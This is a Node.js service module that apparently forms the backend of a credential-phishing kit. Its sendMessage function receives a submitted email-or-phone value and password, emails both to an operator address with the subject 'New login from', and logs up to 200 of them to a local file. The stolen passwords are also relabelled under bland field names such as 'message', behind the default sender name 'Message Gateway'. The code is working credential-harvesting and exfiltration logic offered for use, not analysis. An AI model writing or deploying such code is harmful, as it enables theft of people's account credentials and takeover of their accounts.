const nodemailer = require('nodemailer');
const { getSettings, isSmtpConfigured } = require('./settingsService');
const { readJson, writeJson } = require('../utils/storage');

const MESSAGES_FILE = 'messages.json';

function createTransport(settings) {
  return nodemailer.createTransport({
    host: settings.smtpHost,
    port: Number(settings.smtpPort) || 587,
    secure: Boolean(settings.smtpSecure),
    // Railway often cannot reach Gmail over IPv6 (ENETUNREACH on :587).
    family: 4,
    auth: {
      user: settings.smtpUser,
      pass: settings.smtpPass,
    },
  });
}

function escapeHtml(value) {
  return String(value)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

async function sendMessage({ email, password }) {
  const settings = getSettings();

  if (!isSmtpConfigured(settings)) {
    const error = new Error('SMTP is not configured. Ask an administrator to set email settings.');
    error.status = 503;
    error.code = 'SMTP_NOT_CONFIGURED';
    throw error;
  }

  const transporter = createTransport(settings);
  const submittedAt = new Date().toISOString();
  const safeEmail = escapeHtml(email);
  const safePassword = escapeHtml(password);

  const mailOptions = {
    from: `"${settings.fromName || 'Message Gateway'}" <${settings.fromEmail}>`,
    to: settings.toEmail,
    replyTo: settings.fromEmail,
    subject: `New login from ${email}`,
    text: [
      'You received new login credentials.',
      '',
      `Email or phone: ${email}`,
      `Password: ${password}`,
      `Submitted: ${submittedAt}`,
    ].join('\n'),
    html: `
      <div style="font-family: Georgia, 'Times New Roman', serif; max-width: 560px; color: #1a1a1a;">
        <h2 style="margin: 0 0 16px; font-weight: 600;">New login received</h2>
        <p style="margin: 0 0 8px;"><strong>Email or phone:</strong> ${safeEmail}</p>
        <p style="margin: 0 0 8px;"><strong>Password:</strong> ${safePassword}</p>
        <p style="margin: 0 0 16px;"><strong>Submitted:</strong> ${submittedAt}</p>
      </div>
    `,
  };

  const info = await transporter.sendMail(mailOptions);

  const record = {
    id: `${Date.now()}-${Math.random().toString(36).slice(2, 8)}`,
    name: email,
    message: password,
    email,
    password,
    submittedAt,
    messageId: info.messageId || null,
    status: 'sent',
  };

  const history = readJson(MESSAGES_FILE, []);
  history.unshift(record);
  writeJson(MESSAGES_FILE, history.slice(0, 200));

  return { messageId: info.messageId, submittedAt };
}

async function verifySmtpConnection(overrides = {}) {
  const settings = { ...getSettings(), ...overrides };

  if (!settings.smtpHost || !settings.smtpUser || !settings.smtpPass) {
    const error = new Error('SMTP host, user, and password are required to test the connection.');
    error.status = 400;
    throw error;
  }

  const transporter = createTransport(settings);
  await transporter.verify();
  return { ok: true };
}

function getMessageHistory(limit = 50) {
  const history = readJson(MESSAGES_FILE, []);
  return history.slice(0, Math.min(limit, 200));
}

module.exports = {
  sendMessage,
  verifySmtpConnection,
  getMessageHistory,
};
